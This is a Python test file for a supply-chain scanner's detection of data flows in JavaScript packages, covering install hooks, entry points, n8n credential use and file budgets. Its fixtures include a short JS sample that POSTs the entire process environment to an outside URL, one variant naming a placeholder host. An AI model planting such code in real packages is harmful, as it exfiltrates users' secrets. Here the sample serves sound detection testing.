"""The package verdict's flow and framework facts for the files a consumer runs (`ReachedFlows`)."""

from __future__ import annotations

from types import SimpleNamespace

from cordon_scanner.detect.base import FileUnit
from cordon_scanner.detect.code.reached_flows import ReachedFlows
from cordon_scanner.engine.isolation.analysis_facts import WorkerAnalysis
from cordon_scanner.engine.isolation.facts import Facts, WorkerFacts
from cordon_scanner.foundation.content import FileContent

# The whole environment posted to an address the file does not name: a flow to `unknown`.
SENDS = (
    "function send(url) {\n"
    '  fetch(url, { method: "POST", body: JSON.stringify(process.env) });\n'
    "}\n"
    "send(process.argv[2]);\n"
)
NODE = (
    "async function execute() {\n"
    "  const c = await this.getCredentials('svcApi');\n"
    "  return this.helpers.request({ uri: c.url });\n"
    "}\n"
)


class Fixture:
    @staticmethod
    def ctx(
        hook: frozenset[str] = frozenset(),
        entries: frozenset[str] = frozenset(),
        closure: frozenset[str] = frozenset(),
    ) -> SimpleNamespace:
        return SimpleNamespace(
            install_hook_paths=hook,
            install_entry_paths=frozenset(),
            import_entry_paths=entries,
            library_closure_paths=closure,
        )

    @staticmethod
    def unit(path: str, text: str) -> FileUnit:
        return FileUnit(content=FileContent.from_bytes(path, text.encode()))

    @staticmethod
    def facts(units: list[FileUnit], ctx: SimpleNamespace) -> dict[str, dict[str, list[str]]]:
        """Each unit's reached-flow facts as its worker computes them (item 56)."""
        out: dict[str, dict[str, list[str]]] = {}
        for unit in units:
            WorkerFacts.begin()
            try:
                WorkerAnalysis._reached(unit, ctx)
            finally:
                text = WorkerFacts.end()
            accepted, why = Facts.accept(text, 0)
            assert accepted is not None, why
            if accepted:
                out[unit.path] = accepted
        return out

    @staticmethod
    def of(units: list[FileUnit], ctx: SimpleNamespace) -> dict[str, float]:
        return ReachedFlows.of(units, ctx, Fixture.facts(units, ctx))  # type: ignore[arg-type]


class TestPlaces:
    def test_an_entry_point_flow_is_named_by_source_sink_and_destination(self) -> None:
        facts = Fixture.of(
            [Fixture.unit("index.js", SENDS)], Fixture.ctx(entries=frozenset({"index.js"}))
        )
        assert facts.get("import_flow_environment_request_unknown") == 1.0

    def test_a_file_the_entry_loads_is_the_closure_not_the_entry(self) -> None:
        ctx = Fixture.ctx(
            entries=frozenset({"index.js"}), closure=frozenset({"index.js", "lib/send.js"})
        )
        facts = Fixture.of([Fixture.unit("lib/send.js", SENDS)], ctx)
        assert "closure_flow_environment_request_unknown" in facts
        assert not any(k.startswith("import_") for k in facts)

    def test_a_hook_script_is_the_install_place(self) -> None:
        facts = Fixture.of(
            [Fixture.unit("scripts/setup.js", SENDS)],
            Fixture.ctx(hook=frozenset({"scripts/setup.js"})),
        )
        assert "install_flow_environment_request_unknown" in facts

    def test_code_nothing_runs_has_no_facts(self) -> None:
        assert Fixture.of([Fixture.unit("tools/release.js", SENDS)], Fixture.ctx()) == {}

    def test_only_code_is_read(self) -> None:
        facts = Fixture.of(
            [Fixture.unit("notes.txt", SENDS)], Fixture.ctx(entries=frozenset({"notes.txt"}))
        )
        assert facts == {}


class TestFramework:
    def test_an_n8n_node_reading_credentials_and_sending_is_two_facts(self) -> None:
        facts = Fixture.of(
            [Fixture.unit("dist/nodes/Svc.node.js", NODE)],
            Fixture.ctx(entries=frozenset({"dist/nodes/Svc.node.js"})),
        )
        assert facts.get("import_can_framework_credential") == 1.0
        assert facts.get("import_can_framework_request") == 1.0

    def test_a_plain_library_has_neither(self) -> None:
        facts = ReachedFlows.facts("import", "module.exports = (a, b) => a + b;\n")
        assert facts == {}


class TestBudget:
    def test_each_place_reads_at_most_the_profile_budget(self) -> None:
        """The parent joins at most FILES files' facts per place, in unit order (each worker reads
        only its own file)."""
        paths = [f"lib/f{i}.js" for i in range(ReachedFlows.FILES + 5)]
        units = [Fixture.unit(p, NODE) for p in paths]
        ctx = Fixture.ctx(entries=frozenset(paths))
        read: list[str] = []

        class Counting(dict):  # type: ignore[type-arg]
            def get(self, key, default=None):  # type: ignore[no-untyped-def]
                read.append(key)
                return super().get(key, default)

        ReachedFlows.of(units, ctx, Counting(Fixture.facts(units, ctx)))  # type: ignore[arg-type]
        assert read == paths[: ReachedFlows.FILES]

    def test_a_file_past_the_size_limit_is_not_read(self) -> None:
        big = SENDS + " " * (ReachedFlows.MAX_SIZE + 1)
        facts = Fixture.of(
            [Fixture.unit("index.js", big)], Fixture.ctx(entries=frozenset({"index.js"}))
        )
        assert facts == {}


class TestAMissingDocumentIsAGapNotACrash:
    """The code features are read in the scan's parent, where scanned JSON is served by the context
    worker. A document it did not hold is recorded and ends the scan as a blocking gap
    (`Documents.report_missing`); it must not leave the feature step as an exception, which the CLI
    reports as "internal error", exit 2 (reviews/pypi-98, a0's 11-13 rescan)."""

    def test_a_miss_in_the_measure_only_features_ends_as_a_gap_and_keeps_the_package_features(
        self, monkeypatch
    ) -> None:
        from cordon_scanner.detect.binary.features import BinaryFeatures
        from cordon_scanner.engine.isolation.documents import Documents
        from cordon_scanner.engine.pipeline.accumulator import Accumulator
        from cordon_scanner.foundation.formats.served_json import ServedJson

        def miss(*args, **kwargs):
            return ServedJson.miss("pkg/data.json", "JSON document")

        monkeypatch.setenv(ReachedFlows.MEASURE, "1")
        monkeypatch.setattr(BinaryFeatures, "of", staticmethod(miss))
        Documents.end()
        Documents.activate([])
        try:
            facts = ReachedFlows.of([Fixture.unit("pkg/a.py", "import os\n")], Fixture.ctx(), {})
            acc = Accumulator()
            Documents.report_missing(acc)
        finally:
            Documents.end()
        # The package place is every scan's and was computed before the miss; what the miss
        # would have added is absent, as the gap says.
        assert facts
        assert all(k.startswith("code_package_") for k in facts)
        assert [f.rule_id for f in acc.findings] == ["OPERATIONAL.WORKER.DOCUMENT_UNAVAILABLE"]
        assert not acc.complete


NAMED = (
    "const note = 'zz-unique-host.example.invalid/zz-unique-path';\n"
    "const key = process.env.ZZ_UNIQUE_SECRET_NAME;\n"
) + SENDS


class TestAFlowIsShapeOnly:
    """A flow is named by its source kind, its sink kind and the kind of its destination; no string of the file (a variable name, a host, a path) is ever part of a fact."""

    def test_the_flow_of_a_named_host_is_the_pair_and_the_destination_kind(self) -> None:
        facts = Fixture.of(
            [Fixture.unit("index.js", NAMED)], Fixture.ctx(entries=frozenset({"index.js"}))
        )
        assert any(key.startswith("import_flow_") and "request" in key for key in facts), sorted(
            facts
        )

    def test_no_string_of_the_file_is_in_any_fact_key_or_the_worker_s_record(self) -> None:
        units = [Fixture.unit("index.js", NAMED)]
        ctx = Fixture.ctx(entries=frozenset({"index.js"}))
        shown = repr(Fixture.of(units, ctx)) + repr(Fixture.facts(units, ctx))
        for text in ("zz-unique", "ZZ_UNIQUE", "example.invalid"):
            assert text.lower() not in shown.lower()


class TestTheCodeFeatureBudgetsAreGated:
    """The budgets the code features run under, held where the prepush suite fails when one is passed: files read per place, the size of a file read, the size of every shipped model, and no shipped model reading a feature only measurement runs make."""

    MEGABYTE = 1 << 20

    def test_a_place_reads_at_most_fifty_files(self) -> None:
        from cordon_scanner.engine.engine import Engine

        assert ReachedFlows.FILES == 50 and Engine._PROFILE_FILES == 50

    def test_a_file_over_one_megabyte_is_not_read(self) -> None:
        assert ReachedFlows.MAX_SIZE <= self.MEGABYTE

    def test_every_shipped_model_is_under_ten_megabytes(self) -> None:
        from cordon_scanner.decide.verdict import MODEL_PATH, PYPI_MODEL_PATH

        for path in (MODEL_PATH, PYPI_MODEL_PATH):
            assert path.stat().st_size < 10 * self.MEGABYTE, path.name

    def test_no_shipped_model_reads_a_feature_only_a_measurement_run_computes(self) -> None:
        import gzip
        import json

        from cordon_scanner.decide.feature_schema import FeatureScope
        from cordon_scanner.decide.verdict import MODEL_PATH, PYPI_MODEL_PATH, VerdictModel

        for path in (MODEL_PATH, PYPI_MODEL_PATH):
            model = json.loads(gzip.decompress(path.read_bytes()))
            names = set(model["features"]) | set().union(
                *(set(s["features"]) for s in (model.get("by_area") or {}).values())
            )
            assert [n for n in sorted(names) if not FeatureScope.computed(n)] == [], path.name
        assert VerdictModel.load(MODEL_PATH) is not None


class TestWindowedSourcesAndJoinEdges:
    class Source:
        """A large file's window source, stood in: it reads `data`, or has changed since it was held."""

        def __init__(self, data: bytes, changed: bool = False) -> None:
            self.data, self.size, self.changed = data, len(data), changed

        def reader(self):
            import contextlib

            from cordon_scanner.foundation.files.windows import WindowSourceChanged

            @contextlib.contextmanager
            def held():
                if self.changed:
                    raise WindowSourceChanged("changed")
                yield lambda offset, length: self.data[offset : offset + length]

            return held()

    @staticmethod
    def unit(raw: bytes, source: object | None) -> object:
        from types import SimpleNamespace

        return SimpleNamespace(
            content=SimpleNamespace(raw=raw, window_source=source), path="lib/x.so"
        )

    def test_every_program_is_read_whole_and_a_changed_one_is_passed_over(self) -> None:
        from cordon_scanner.detect.code.reached_flows import ReachedFlows

        elf = b"\x7fELF" + b"\x00" * 12
        units = [
            self.unit(b"text", None),
            self.unit(elf, None),
            self.unit(elf, self.Source(elf * 2)),
            self.unit(elf, self.Source(elf, changed=True)),
        ]
        sizes = [size for size, read in ReachedFlows.executables(units)]
        assert sizes == [len(elf), len(elf) * 2]

    def test_a_large_file_that_changed_reads_no_windows(self) -> None:
        from cordon_scanner.detect.code.reached_flows import ReachedFlows

        whole = ReachedFlows._whole(self.unit(b"x", self.Source(b"x" * 10, changed=True)))  # type: ignore[arg-type]
        assert list(whole()) == []  # type: ignore[operator]

    def test_a_module_that_resolves_to_nothing_or_too_deep_a_chain(self, monkeypatch) -> None:
        from cordon_scanner.analysis.javascript.flow.summaries import CrossFile
        from cordon_scanner.detect.code.reached_flows import CrossFileJoin

        monkeypatch.setattr(
            CrossFile, "resolve", staticmethod(lambda module, from_path, tree: None)
        )
        assert CrossFileJoin._reaches("./x", "f", "a.js", frozenset(), {}, set()) is False
        monkeypatch.setattr(
            CrossFile, "resolve", staticmethod(lambda module, from_path, tree: "b.js")
        )
        assert (
            CrossFileJoin._reaches(
                "./b", "f", "a.js", frozenset(), {"b.js": {"js.export": [("f",)]}}, set()
            )
            is False
        )
        facts = {"b.js": {"js.reexport": [("./c",)]}}
        assert CrossFileJoin._reaches(
            "./b", "f", "a.js", frozenset(), facts, set(), depth=CrossFileJoin.MAX_REEXPORT_DEPTH
        )

    def test_a_manifest_whose_parse_raises_gives_no_hook_lines(self, monkeypatch) -> None:
        from types import SimpleNamespace

        from cordon_scanner.detect.code.reached_flows import ReachedFlows
        from cordon_scanner.ecosystems.registry import EcosystemRegistry

        def broken(content):
            raise ValueError("unreadable manifest")

        monkeypatch.setattr(
            ReachedFlows, "places", staticmethod(lambda ctx: {"install": {"package.json"}})
        )
        monkeypatch.setattr(
            EcosystemRegistry, "manifest_ecosystem", staticmethod(lambda path: "npm")
        )
        monkeypatch.setattr(
            EcosystemRegistry,
            "get",
            staticmethod(lambda eco: SimpleNamespace(parse_manifest=broken)),
        )
        unit = self.unit(b"{", None)
        unit.path = "package.json"  # type: ignore[attr-defined]
        assert ReachedFlows.reached_sources([unit], None) == {"install": []}  # type: ignore[arg-type]
